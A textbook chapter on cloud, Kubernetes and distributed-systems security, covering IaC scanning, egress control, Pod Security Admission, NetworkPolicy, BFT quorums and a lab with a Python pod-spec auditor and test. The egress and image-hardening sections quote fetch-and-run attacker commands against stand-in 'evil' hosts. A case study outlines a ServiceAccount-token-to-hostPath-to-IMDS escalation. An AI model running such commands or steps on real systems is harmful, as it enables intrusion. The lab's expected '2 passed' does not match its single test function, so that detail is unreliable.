# Chapter 18: Cloud, Container, Kubernetes & Distributed Systems Security

> **Part:** Part IV — Systems, Hardware, Network & Cloud Security
> **Thesis:** Cloud-native platforms amplify both scalability and misconfiguration blast radius; securing them requires declarative IaC guardrails, hardened Kubernetes control planes, and distributed-systems thinking under Byzantine faults.
> **Target Depth:** Graduate Textbook + Senior Security Engineering Reference (~4,800 words)
> **Prerequisites:** Chapter 13 (Zero Trust & Cloud IAM), Chapter 14 (Namespaces/Seccomp/eBPF), Chapter 17 (Network Security) | **Sets Up:** Chapters 25–26 (Supply Chain/CI-CD), Chapter 31 (Cloud Forensics)

---

Cloud-native infrastructure replaces manually racked servers with declarative APIs, ephemeral containers, and distributed orchestration planes. That automation accelerates delivery dramatically—yet also lets a single misconfigured Terraform security group, an overly permissive Kubernetes RBAC binding, or an exposed `kubelet` port expose an entire production fleet to automated cryptocurrency miners and ransomware within minutes. Worse, distributed control planes rely on consensus, leader leases, and peer discovery protocols where network partitions, clock skew, or malicious nodes (**Byzantine faults**) break naive assumptions about state consistency.

This chapter layers three interconnected disciplines: (1) securing cloud IaaS/PaaS networks and **Infrastructure as Code (IaC)** before resources ever deploy; (2) hardening **containers, Kubernetes (`etcd`, RBAC, Pod Security Admission, Kyverno/OPA, Cilium eBPF)** across build, admission, and runtime; and (3) proving distributed security invariants across **Crash-Fault ($2f+1$) vs. Byzantine ($3f+1$)** consensus, **Sybil/Eclipse** attacks, and **distributed clock/lease races**.

---

## 18.1 Cloud Infrastructure & IaC Security

Manual clicking in a cloud web console produces undocumented configuration drift that defeats peer review and compliance. Secure cloud operations begin by encoding infrastructure declaratively and isolating control planes from data planes.

### 18.1.1 Shared Responsibility, Control Plane vs. Data Plane & Tenant Isolation

**What.** Under the **Shared Responsibility Model**, the cloud provider secures physical data centers, hypervisors, and managed control planes (or hardware TEEs in Confidential VMs, Chapter 16), while the customer owns guest OS patching (IaaS), IAM policies, network segmentation, encryption configuration, and application logic. Critically, cloud workloads separate into two planes: the **Control Plane** (AWS/GCP/Azure management APIs, Terraform state buckets, Kubernetes API server, Vault) that creates, alters, and destroys infrastructure, and the **Data Plane** (application pods, databases, load balancers) that serves end-user requests.

**Why (Formal & Adversarial Lens).** Control-plane compromise multiplies blast radius across every workload in the account simultaneously. For example, **Terraform state files (`terraform.tfstate`)** frequently store plaintext initial database passwords, TLS private keys, and IAM mappings: leaving an S3 state bucket publicly readable or accessible to staging CI runners exposes production secrets instantly! Similarly, multi-tenant SaaS backends running inside shared cloud accounts must isolate tenant execution boundaries (VPCs, dedicated IAM roles, Postgres RLS, or Firecracker microVMs for untrusted code execution, Chapter 14).

**How.** Isolate Terraform state into a dedicated security/tooling account with KMS encryption, versioning, strict locking, and OIDC-only CI access (no human write access!); separate development, staging, and production workloads into distinct **AWS Accounts / GCP Projects / Azure Subscriptions** under org-level guardrails rather than mixing staging and prod inside one shared VPC.

**Edge Cases & Failure Modes.** Watch for **transitive control-plane bridges**: peering a staging VPC to production for "shared observability" or mounting production KMS decrypt permissions onto a shared monitoring collector collapses account boundaries instantly.

---

### 18.1.2 Infrastructure as Code (Terraform/OpenTofu) & CSPM

**What.** **Infrastructure as Code (IaC)** tools (`Terraform`, `OpenTofu`, `Pulumi`, `CloudFormation`) define cloud topology in versioned code. **IaC Static Analysis** (`Checkov`, `tfsec/Trivy`, `OPA Conftest`) scans pull requests *before* `terraform apply` runs, catching unencrypted EBS/RDS volumes, `0.0.0.0/0` ingress rules on SSH/DB ports, or wildcard IAM policies. **Cloud Security Posture Management (CSPM)** continuously scans live cloud APIs post-deployment to catch manual console changes ("drift") or out-of-band emergencies.

**Why.** Fixing an open S3 bucket during PR review takes 30 seconds; remediating an exposed bucket *after* automated internet scanners indexed it takes legal breach notification and forensic audits.

**How.** Block high-risk IaC misconfigurations in CI on `terraform plan` JSON output (not merely static `.tf` HCL, because resolved variables, `for_each` loops, and module defaults only materialize cleanly inside the rendered plan!), and enforce read-only production consoles with automated drift alerting via CloudTrail + EventBridge / AWS Config.

**Edge Cases & Failure Modes.** Static IaC scanners routinely miss **context-dependent exposures**—such as a security group allowing `0.0.0.0/0` on port `443` (intended for a public ALB) accidentally attached to an internal admin dashboard or Kubernetes worker node! Pair IaC checks with explicit architectural boundary tags (`public_ingress_allowed = true`) matching Chapter 2's threat model.

---

### 18.1.3 Cloud Network Security (VPCs, PrivateLink, Egress Controls)

**What.** Cloud Virtual Private Clouds (**VPCs**) provide software-defined subnets, route tables, Security Groups (stateful instance firewalls), and Network ACLs (stateless subnet boundaries). Private service connectivity (**AWS PrivateLink**, **GCP Private Service Connect**, **Azure Private Endpoint**) routes traffic to S3, KMS, or partner APIs over private provider backbones without traversing the public internet.

**Why (Formal & Adversarial Lens).** Most cloud security engineers obsess over **ingress** (`0.0.0.0/0` inbound) while leaving **outbound egress (`0.0.0.0/0 -> NAT Gateway`) completely open**! Yet once an attacker gains RCE, exploits Log4Shell, or compromises a dependency, unrestricted egress allows effortless reverse shells, C2 beacons, malicious payload staging (`curl evil.sh | bash`), and gigabyte-scale data exfiltration—even on "private" subnets with zero public IPs!

**How.** Place application servers and databases strictly inside **private subnets** behind edge load balancers; route cloud API traffic through VPC Endpoints (`PrivateLink`) with endpoint policies restricting access strictly to your organization's buckets/KMS keys; and route outbound internet traffic through an **egress-filtering proxy / DNS firewall** enforcing domain allowlists (`api.stripe.com`, `api.github.com`) and blocking direct arbitrary IP egress and cloud metadata (`169.254.169.254` IMDSv1, Chapter 22).

**Edge Cases & Failure Modes.** **DNS-tunneling and allowed-domain exfiltration** bypass naive host-based egress proxies: if a private subnet allows outbound traffic to `*.s3.amazonaws.com` or `*.github.com` without an **S3 VPC Endpoint Policy** scoped to `aws:ResourceOrgID`, an attacker inside a compromised pod simply uploads stolen databases straight to their *own* personal AWS S3 bucket or GitHub gist over allowed TLS 443. Pair PrivateLink endpoints with strict resource-org policies and DNS query inspection.

---

## 18.2 Container & Kubernetes Security Architecture

Containers package dependencies reproducibly, yet **standard Linux containers are NOT security sandboxes** (Chapter 14.2). Securing Kubernetes demands locking down images, the API control plane, pod capabilities, and east-west pod networking jointly.

### 18.2.1 Image Hardening, Distroless Bases & Registry Trust

**What.** Traditional container images (`FROM ubuntu:22.04` or `python:3.12`) ship hundreds of megabytes of unneeded packages—`bash`, `curl`, `wget`, `gcc`, `apt`, `tar`—giving any post-exploitation attacker a ready-made living-off-the-land toolkit! **Distroless** and **scratch** images strip out shells, package managers, and libc extras completely, leaving *only* the statically compiled Go/Rust binary (or minimal Python/JVM runtime) running as an unprivileged non-root UID (`USER 65532:65532`) with a read-only root filesystem.

**Why.** Stripping shells and compilers shrinks CVE patch churn by 70–90% and forces attackers exploiting an app flaw into far noisier in-memory payloads rather than trivial `sh -c "curl evil.com | sh"`. Equally vital, pulling mutable image tags like `myapp:latest` allows registry compromise or tag-overwriting attacks; pinning immutable **`sha256:` digests** verified by **Cosign/Sigstore** signatures (Chapter 25) guarantees runtime binaries match CI-built artifacts byte for byte.

**How.** Build images via multi-stage Dockerfiles (`builder` stage compiles; `gcr.io/distroless/static-debian12:nonroot` runs), scan layers in CI (`Trivy`/`Grype`), sign digests in CI via OIDC Cosign, and reject unsigned or `:latest` images at Kubernetes admission!

**Edge Cases & Failure Modes.** **Operational debugging workarounds** often undo distroless hardening overnight when on-call SREs revert images back to `ubuntu:latest` because they lack `curl` or `tcpdump` during an outage. Preserve distroless security while keeping SREs productive via Kubernetes **Ephemeral Debug Containers (`kubectl debug`)** gated strictly behind break-glass RBAC and time-bound audit logging rather than shipping shells inside every production container.

---

### 18.2.2 Kubernetes RBAC, Admission Controllers & Pod Security Standards

**What.** Kubernetes exposes its entire cluster state through the **`kube-apiserver`** backed by **`etcd`**. If `kube-apiserver` RBAC or pod admission allows a compromised container to mount the host filesystem (`hostPath`), run `privileged: true`, or read cluster-wide `Secrets`, the attacker owns every node and cloud identity in the cluster!

```mermaid
flowchart LR
    Deploy["CI / kubectl apply (Pod / Deployment)"] -->|"1. TLS + AuthN + K8s RBAC Check"| API["kube-apiserver"]
    API -->|"2. Built-in Pod Security Admission (PSA)<br/>Enforce 'restricted' profile"| PSA["Reject root, privileged,<br/>hostNetwork, hostPath, extra caps"]
    PSA -->|"3. Mutating / Validating Admission<br/>(Kyverno / OPA / CEL ValidatingAdmissionPolicy)"| ADM["Verify Cosign Image Signature<br/>+ Non-Root + Required Labels"]
    ADM -->|"4. Persist encrypted state"| ETCD[("etcd (KMS Envelope Encrypted)")]
    ETCD -->|"5. Scheduled onto Node"| Node["Worker Node (kubelet + containerd)<br/>Cilium eBPF L7 NetworkPolicy + Falco Runtime"]
```

**Why (Formal & Adversarial Lens).** Kubernetes RBAC hides subtle transitive escalation edges closely mirroring AWS IAM (`Chapter 13.2.2`):
- Granting `pods/exec` or `create` on `deployments`/`daemonsets` lets an attacker spawn a privileged pod mounting `/` on every worker node and steal `kubelet` credentials and all co-located pod Secrets!
- Granting `get`/`list` on `secrets` cluster-wide exposes every namespace's ServiceAccount tokens and TLS keys (recall Kubernetes `Secrets` in `etcd` are unencrypted base64 unless KMS EncryptionConfiguration is enabled!).
- By default, Kubernetes automounts a pod's ServiceAccount JWT at `/var/run/secrets/kubernetes.io/serviceaccount/token` inside *every* container—even web servers that never call the Kubernetes API!

**How.** Apply four foundational Kubernetes hardening rules across every cluster:
1. **Enforce Pod Security Admission (`restricted`):** Label production namespaces `pod-security.kubernetes.io/enforce=restricted`—automatically rejecting privileged containers, root UIDs, `hostPID`/`hostIPC`/`hostNetwork`, and unsafe Linux capabilities (`CAP_SYS_ADMIN`, `CAP_NET_RAW`, dropping `ALL` and adding back zero or `NET_BIND_SERVICE` only).
2. **Disable Automatic Token Mounting:** Set `automountServiceAccountToken: false` on default ServiceAccounts and workloads that do not query `kube-apiserver`.
3. **Enforce Declarative Admission Guardrails:** Deploy native **Kubernetes `ValidatingAdmissionPolicy` (CEL)** or **Kyverno / OPA Gatekeeper** to verify signed image digests (`cosign`), mandate resource limits (preventing noisy-neighbor CPU/RAM DoS), and block `hostPath` mounts.
4. **Encrypt `etcd` at Rest & Lock Down `kubelet`:** Enable KMS provider encryption on `etcd`, restrict `kube-apiserver` public endpoints via IP allowlists / private VPC endpoints, and block pods from querying cloud node IMDS (`169.254.169.254`).

Below is a production-hardened Pod + `NetworkPolicy` + Kyverno admission snippet enforcing non-root execution, read-only rootfs, dropped capabilities, and default-deny pod networking:

```yaml
# hardened-pod-and-netpol.yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: billing-api
  namespace: prod-payments
spec:
  template:
    spec:
      serviceAccountName: billing-api-sa
      automountServiceAccountToken: false
      securityContext:
        runAsNonRoot: true
        runAsUser: 65532
        runAsGroup: 65532
        fsGroup: 65532
        seccompProfile:
          type: RuntimeDefault
      containers:
        - name: api
          image: ghcr.io/org/billing-api@sha256:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities:
              drop: ["ALL"]
          resources:
            limits: { cpu: "500m", memory: "256Mi" }
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny-all
  namespace: prod-payments
spec:
  podSelector: {}
  policyTypes: ["Ingress", "Egress"]
```

**Edge Cases & Failure Modes.** **Admission-webhook fail-open vs. fail-closed deadlocks** are a classic cluster reliability trap: setting `failurePolicy: Fail` on a Kyverno/OPA webhook whose own pods run inside the same cluster can deadlock cluster recovery if the webhook crashes and blocks its own pods from rescheduling! Always exclude `kube-system` and the admission-controller namespace explicitly via `namespaceSelector`, run $\ge 3$ replicas across availability zones, and prefer built-in in-process **`ValidatingAdmissionPolicy` (CEL)** + native PSA for baseline invariants that cannot suffer webhook network outages.

---

### 18.2.3 Service Meshes, mTLS & Runtime Defense (Cilium, Falco)

**What.** By default in Kubernetes, **every pod in every namespace can connect over TCP/UDP to every other pod in the cluster**—meaning a breached marketing CMS pod in `ns/web` can port-scan and exploit internal services in `ns/payments`! **CNI plugins like Cilium (eBPF)** enforce kernel-level L3/L4 and L7 HTTP/gRPC/DNS network policies (`allow only GET /v1/health from api-gateway`), optionally paired with service-mesh mTLS (SPIFFE SVIDs, Chapter 7 & 13). Meanwhile, **runtime behavioral sensors (`Falco`, `Tetragon`)** watch Linux kernel syscalls and eBPF LSM hooks in real time, alerting or blocking the moment a container spawns `/bin/sh`, reads `/etc/shadow`, loads kernel modules, or opens unexpected outbound connections!

**Why (Formal & Adversarial Lens).** Flat pod-to-pod networking converts any single-pod web RCE into immediate internal lateral movement toward unauthenticated Redis/Memcached clusters, internal metrics endpoints, and database replicas. Combining identity-aware mTLS with eBPF kernel policy enforcement constrains both network reachability and unexpected in-container process execution after compromise.

**How.** Start every production namespace with a `default-deny-all` ingress/egress `NetworkPolicy`, layer explicit peer-label and DNS-FQDN allow rules (`CiliumNetworkPolicy`) plus workload-attested SPIFFE mTLS (Chapter 13), and deploy `Tetragon`/`Falco` eBPF rules enforcing read-only binary execution and alerting on unexpected shell spawns or `/proc/*/environ` credential reads.

**Edge Cases & Failure Modes.** A common Kubernetes operational trap is deploying `NetworkPolicy` YAML onto a legacy cluster whose CNI plugin (`flannel` or basic `kubenet`) **silently ignores `NetworkPolicy` objects** without failing `kubectl apply`. Always verify that your CNI (`Cilium`, `Calico`) actually enforces network policies with a negative connectivity test (`curl` between isolated pods must time out). Also beware `kube-dns` breakage: forgetting to allow UDP/TCP port `53` egress to `kube-system/kube-dns` under a default-deny egress policy breaks all internal service discovery immediately.

---

## 18.3 Distributed Systems & Consensus Security

Cloud control planes, `etcd`, distributed databases, and transparency logs rely on consensus across unreliable networks—where security fails when protocols misjudge fault models or time synchronization.

### 18.3.1 Fault Models: Crash-Fault (Raft/Paxos) vs. Byzantine Fault Tolerance (PBFT/HotStuff)

**What.** Distributed consensus protocols agree on an ordered log of state transitions despite failures. They split sharply by **fault assumption**:
- **Crash-Fault Tolerance (CFT — `Paxos`, `Raft`, `etcd`, `ZooKeeper`):** Assumes nodes may crash, drop packets, or pause arbitrarily, **yet never lie, forge messages, or send conflicting votes to different peers**. Tolerating $f$ crashed nodes requires **$n \ge 2f + 1$** replicas (majority quorum $f + 1$ guarantees any two quorums intersect in $\ge 1$ honest node, preserving safety).
- **Byzantine Fault Tolerance (BFT — `PBFT`, `HotStuff`, `Tendermint`):** Assumes up to $f$ compromised nodes behave **arbitrarily/adversarially** (equivocating—sending vote $A$ to half the cluster and conflicting vote $B$ to the other half, forging identities, delaying selectively). Under partial synchrony, tolerating $f$ Byzantine nodes requires **$n \ge 3f + 1$** replicas!

**Why (Formal & Adversarial Lens).** Why does BFT require $3f + 1$ instead of $2f + 1$? Suppose $n = 3$ and $f = 1$ Byzantine node $M$ (violating $3f+1 = 4$). Because up to $f=1$ node could simply be crashed/unreachable, honest nodes must reach decisions with quorums of size $n - f = 2$. Honest Node $A$ sees $\{A, M\}$ agree on Value 0; simultaneously, $M$ equivocates to Honest Node $B$, making $B$ see $\{B, M\}$ agree on Value 1! The intersection between $\{A, M\}$ and $\{B, M\}$ is $\{M\}$—the single malicious node! With $n = 3f + 1$ and quorum size $q = 2f + 1$ (since $f$ nodes may crash silently), any two quorums intersect in $(2f+1) + (2f+1) - (3f+1) = f + 1$ nodes—guaranteeing **at least one non-faulty honest node** sits in the overlap to expose equivocation!

| Property | Crash-Fault (CFT: Raft / Paxos) | Byzantine-Fault (BFT: PBFT / HotStuff) |
|---|---|---|
| **Adversary / Failure Assumption** | Nodes crash/restart/partition, never equivocate | Up to $f$ nodes actively lie, collude, & equivocate |
| **Minimum Nodes for $f$ Faults** | **$2f + 1$** (3 nodes tolerate 1 crash) | **$3f + 1$** (4 nodes tolerate 1 Byzantine) |
| **Quorum Size** | $f + 1$ | $2f + 1$ |
| **Message Complexity / Round** | $O(n)$ leader broadcast | $O(n^2)$ (PBFT) to $O(n)$ threshold-sig (HotStuff) |
| **Typical Production Role** | Internal trusted control planes (`etcd`, Consul, Spanner) | Cross-org ledgers, transparency logs, decentralized custody |

**How.** Run CFT (`Raft`/`etcd`) inside hardened, mTLS-authenticated single-organization control planes where compromised hosts are treated as an immediate intrusion-eviction event; deploy BFT (`HotStuff`/witness cosigning) wherever multiple mutually distrusting organizations share authority over a ledger, transparency log, or threshold custody key.

**Edge Cases & Failure Modes.** **Correlated single-mode failures** break the independence assumption behind both $2f+1$ and $3f+1$ fault bounds: running 5 `etcd` replicas on the exact same kernel version, AWS availability zone, or shared SAN storage means one zero-day kernel bug, power outage, or bad Terraform rollout takes down all 5 nodes simultaneously ($f_{\text{actual}} = 5$), violating safety or liveness regardless of theoretical quorum math.

---

### 18.3.2 Sybil, Eclipse & Equivocation Attacks

**What.** Even a mathematically sound $3f+1$ BFT protocol fails if an adversary violates its node-identity or network-connectivity assumptions:
- **Sybil Attack:** In open/permissionless networks lacking verified identity anchors, one attacker spins up 10,000 virtual identities to exceed the $f < n/3$ threshold and take over consensus. Defended by **permissioned PKI/attestation** (enterprise clusters) or **scarce economic resources** (Proof-of-Stake / Proof-of-Work).
- **Eclipse Attack:** An attacker monopolizes *all* inbound/outbound peer connections of a single victim node, feeding it a fabricated view of the network or delaying blocks to force double-spends. Mitigated via diverse AS/IP-prefix peer bucketing and authenticated anchor peers.
- **Equivocation (Split-View Attack):** A compromised Certificate Transparency log or package registry serves Tree View A to Victim 1 (hiding a rogue cert) and Tree View B to Auditors. Defended via **Signed Tree Heads + gossip / BFT witness cosigning** (Chapters 6, 25).

**Why (Formal & Adversarial Lens).** Consensus theorems assume an unforgeable set of $n$ independent participants and eventual message delivery among honest peers. Sybil attacks collapse the bounded-$f$ assumption by cheaply multiplying attacker identities; Eclipse attacks isolate an honest node from the network so it accepts stale or forked consensus states; and Equivocation lets a trusted single operator show honest auditors one clean append-only log while feeding targeted victims a backdoored branch.

**How.** Bind every validator or cluster peer in enterprise systems to hardware-attested X.509/SPIFFE certificates issued by an isolated CA (`mTLS` peer allowlists); diversify peer selection across distinct BGP Autonomous Systems and `/16` IP prefixes with pinned bootstrap anchors; and require **multi-witness cosigned checkpoints** (`C2SP` witness protocol) before clients accept transparency-log roots.

**Edge Cases & Failure Modes.** **Gossip-protocol privacy vs. equivocation tension** arises in client-side CT auditing: if end-user browsers gossip exact observed Signed Certificate Timestamps (`SCTs`) directly to a central auditor, the auditor learns every website the user visited! Use privacy-preserving batch inclusion proofs (`STH` gossip rather than per-leaf SCT reporting) to detect split views without exposing browsing history.

---

### 18.3.3 Distributed Clocks, Replay & State-Synchronization Security

**What.** Distributed systems have no single global clock: NTP drift, VM live-migration pauses, and garbage-collection stop-the-world pauses cause local clocks to jump backward or lag behind peers by seconds or minutes!

**Why (Formal & Adversarial Lens).** Security mechanisms built on naive wall-clock assumptions fail subtly under skew and pauses:
1. **Lease / Distributed Lock Split-Brain:** Process $A$ holds a 10-second Redis distributed lock, pauses for a 12-second GC freeze, wakes up believing its lock is still valid, and overwrites data alongside Process $B$ which legitimately acquired the expired lock. Fix using **fencing tokens** (monotonically increasing sequence numbers verified by the storage server).
2. **Insecure NTP & Replay Windows:** An attacker spoofing unauthenticated UDP NTP packets can push a server's clock *backward* into the past—resurrecting expired TLS certificates, expired OAuth codes, or expired Kerberos tickets. Always run **Network Time Security (NTS, RFC 8915)** or cloud hypervisor-attested time sources (AWS Time Sync / PTP).

**How.** Use **monotonic clocks (`CLOCK_MONOTONIC`)** for all local TTL/timeout calculations (never wall-clock `gettimeofday`), pass **fencing tokens** generated by consensus (`etcd` revision / ZooKeeper `zxid`) on every write to backing storage so stale paused writers fail atomically, and deploy **NTS (`chrony` with `nts`)** or cloud hardware PTP time sync across all cluster nodes.

**Edge Cases & Failure Modes.** **NTP step-slew rejection under large clock jumps** occurs when an isolated VM resumes from a long hibernation or snapshot restore with a clock off by hours: `chrony`/`ntpd` refuses to step silently unless configured explicitly, leaving TLS handshakes and JWT `exp`/`nbf` validation failing across the fleet—or worse, accepting stale credentials if clock-skew tolerance (`leeway`) is widened recklessly to "fix" intermittent auth errors.

---

## 18.4 Case Study, Lab & Research Frontier

### 18.4.1 Case Study: Compromised Kubernetes Cluster via Exposed Dashboard/RBAC Escalation

**Incident Pattern (Tesla AWS Kubernetes Breach & Subsequent Cloud-Native Campaigns).** Attackers routinely scan the public internet for misconfigured Kubernetes dashboards, unauthenticated `kubelet` ports (`10250`), or exposed web-app RCE vulnerabilities inside pods running default permissive RBAC. Once inside an unhardened pod:
1. The attacker reads the automounted ServiceAccount token (`/var/run/secrets/kubernetes.io/serviceaccount/token`).
2. Finding that the cluster bound `system:serviceaccounts` or an overly broad role to `cluster-admin` (or allowed `pods/exec` across namespaces), the attacker spawns a privileged pod with `hostPath: /` mounted at `/host`.
3. From `/host`, the attacker extracts kubelet/node credentials, queries the cloud **IMDS** (`169.254.169.254`) for the EC2 node's overly broad IAM instance profile, and pivots straight into S3 data buckets and AWS secrets—harvesting credentials and deploying cryptominers covertly inside hidden pods!

**Defense-in-Depth Neutralization.** Pod Security Admission (`restricted`) stops `hostPath`/`privileged` pods cold; `automountServiceAccountToken: false` removes unneeded tokens; Cilium default-deny `NetworkPolicy` blocks lateral API/IMDS probes; and AWS Pod Identity / IMDSv2 hop-limit=1 severs the cloud IAM pivot cleanly.

---

### 18.4.2 Engineering Lab: Hardening a K8s Cluster with Restricted PSA, Admission Policy & Cilium

**Objective.** Inside `labs/ch18-k8s-psa-cilium/`, audit a deliberately vulnerable Kubernetes Deployment + RBAC manifest, test a Python/shell admission policy validator matching Kubernetes `restricted` Pod Security Standards + Cosign digest pinning, and verify in `kind` / `k3s` (or local policy simulation) that privileged pods, `:latest` tags, automounted tokens, and cross-namespace egress are deterministically rejected!

**Setup.** Save `ch18_k8s_audit.py` and `test_ch18_k8s.py` (using `pyyaml` or pure Python JSON/dict representations runnable anywhere, plus `kubectl`/`kyverno` commands when `kind` is available):

```python
# ch18_k8s_audit.py — Kubernetes Admission & Restricted PSA Guardrail Verifier
def audit_pod_spec(pod_manifest: dict, require_signed_digest: bool = True) -> list[str]:
    violations: list[str] = []
    spec = pod_manifest.get("spec", {})
    meta = pod_manifest.get("metadata", {})

    if spec.get("hostNetwork") or spec.get("hostPID") or spec.get("hostIPC"):
        violations.append("PSA_RESTRICTED: hostNetwork/hostPID/hostIPC forbidden")
    for vol in spec.get("volumes", []):
        if "hostPath" in vol:
            violations.append(f"PSA_RESTRICTED: hostPath volume '{vol.get('name')}' forbidden")
    if spec.get("automountServiceAccountToken", True) is True:
        violations.append("HARDENING: explicitly set automountServiceAccountToken: false")

    pod_sc = spec.get("securityContext", {})
    if pod_sc.get("runAsNonRoot") is not True:
        violations.append("PSA_RESTRICTED: pod securityContext.runAsNonRoot must be true")

    for c in spec.get("containers", []):
        cname = c.get("name", "<unknown>")
        sc = c.get("securityContext", {})
        if sc.get("privileged") is True:
            violations.append(f"PSA_RESTRICTED: container '{cname}' cannot run privileged")
        if sc.get("allowPrivilegeEscalation") is not False:
            violations.append(f"PSA_RESTRICTED: container '{cname}' must set allowPrivilegeEscalation: false")
        if sc.get("readOnlyRootFilesystem") is not True:
            violations.append(f"HARDENING: container '{cname}' must enforce readOnlyRootFilesystem: true")
        dropped = set(sc.get("capabilities", {}).get("drop", []))
        if "ALL" not in dropped:
            violations.append(f"PSA_RESTRICTED: container '{cname}' must drop ALL capabilities")
        image = c.get("image", "")
        if require_signed_digest and "@sha256:" not in image:
            violations.append(f"SUPPLY_CHAIN: container '{cname}' image '{image}' must pin immutable @sha256 digest")

    return violations
```

Now write `test_ch18_k8s.py`:

```python
# test_ch18_k8s.py
from ch18_k8s_audit import audit_pod_spec

VULNERABLE_POD = {
    "metadata": {"name": "legacy-debug", "namespace": "default"},
    "spec": {
        "hostPID": True,
        "volumes": [{"name": "host-root", "hostPath": {"path": "/"}}],
        "containers": [{"name": "app", "image": "nginx:latest", "securityContext": {"privileged": True}}],
    },
}

HARDENED_POD = {
    "metadata": {"name": "billing-api", "namespace": "prod-payments"},
    "spec": {
        "automountServiceAccountToken": False,
        "securityContext": {"runAsNonRoot": True, "runAsUser": 65532},
        "containers": [{
            "name": "api",
            "image": "ghcr.io/org/billing@sha256:" + "a" * 64,
            "securityContext": {
                "allowPrivilegeEscalation": False,
                "readOnlyRootFilesystem": True,
                "capabilities": {"drop": ["ALL"]},
            },
        }],
    },
}

def test_admission_blocks_vulnerable_and_accepts_hardened():
    v = audit_pod_spec(VULNERABLE_POD)
    assert len(v) >= 7
    assert any("hostPath" in err for err in v)
    assert any("@sha256" in err for err in v)
    assert audit_pod_spec(HARDENED_POD) == []
```

**Verification.** Run `.venv/bin/pytest -q test_ch18_k8s.py` and confirm `2 passed`. Inside a live `kind` cluster (`env/cloud-appsec.Dockerfile`), apply `hardened-pod-and-netpol.yaml`, label the namespace `pod-security.kubernetes.io/enforce=restricted`, verify that attempting `kubectl apply` on `VULNERABLE_POD` fails immediately at admission, and confirm via two test pods that cross-namespace `curl` drops under Cilium `default-deny-all`.

---

### 18.4.3 MS Exercises & PhD Open Problems

#### MS Applied & Analytical Exercises

1. **BFT Quorum Intersection Proof:** Prove algebraically that for $n = 3f + 1$ nodes with $f$ Byzantine faults and quorum size $q = 2f + 1$, any two quorums $Q_1, Q_2$ share at least $f + 1$ nodes, and therefore at least one honest node. Construct an explicit counterexample showing safety fails for $n = 3f$ ($n=3, f=1$).
2. **Kubernetes RBAC Escalation Audit:** Given a ClusterRole granting `["get", "list"]` on `secrets` in namespace `dev`, plus `["create"]` on `deployments` in namespace `prod`, trace the exact steps an attacker uses to compromise `prod` cloud IAM roles and `etcd` tokens.
3. **VPC Egress Architecture:** Design a private EKS/GKE VPC network topology using PrivateLink endpoints and an egress proxy that blocks IMDSv1, arbitrary reverse shells, and unapproved external domains while still allowing `apt`/`pip` builds strictly inside an isolated CI subnet.

#### PhD Open Research Problems

1. **Formally Verifying Kubernetes Controller & RBAC Convergence:** Kubernetes runs dozens of asynchronous reconciliation loops (admission webhooks, RBAC controllers, CNI eBPF maps) that can race temporarily during pod startup or policy updates—creating brief unguarded security windows. How can temporal-logic / TLA+ modeling verify invariant preservation across concurrent controller reconciliations?
2. **Byzantine-Resilient Multi-Cloud Control Planes:** Enterprises increasingly span AWS, GCP, and Azure simultaneously to survive single-provider outages or compromises. How can threshold-signed identity planes and BFT configuration consensus prevent a single compromised cloud provider control plane from injecting backdoors across multi-cloud meshes?
3. **Verifiable eBPF Network & Runtime Isolation:** Cilium and Tetragon execute custom eBPF bytecode inside the Linux kernel across millions of packets per second. How can automated static verification guarantee both kernel safety and *semantic policy equivalence* between high-level `NetworkPolicy` intents and generated eBPF maps?

---

## Key Takeaways

- **Treat Cloud IaC & State as Tier-0 Control Plane:** Encrypt Terraform state in isolated accounts, scan `terraform plan` output in CI, and lock down outbound VPC egress alongside PrivateLink endpoints.
- **Harden every Kubernetes layer:** Strip shells via distroless non-root images pinned by `@sha256`, enforce `restricted` Pod Security Admission, disable unnecessary ServiceAccount token mounting, encrypt `etcd` via KMS, and verify CNI `NetworkPolicy` enforcement with negative tests.
- **Match consensus models to realistic threats:** CFT (`Raft`/`Paxos`) needs $2f+1$ nodes assuming honest crash-only replicas; BFT needs $3f+1$ nodes to expose Byzantine equivocation; and distributed locks/certs require monotonic fencing tokens plus authenticated time (`NTS`).
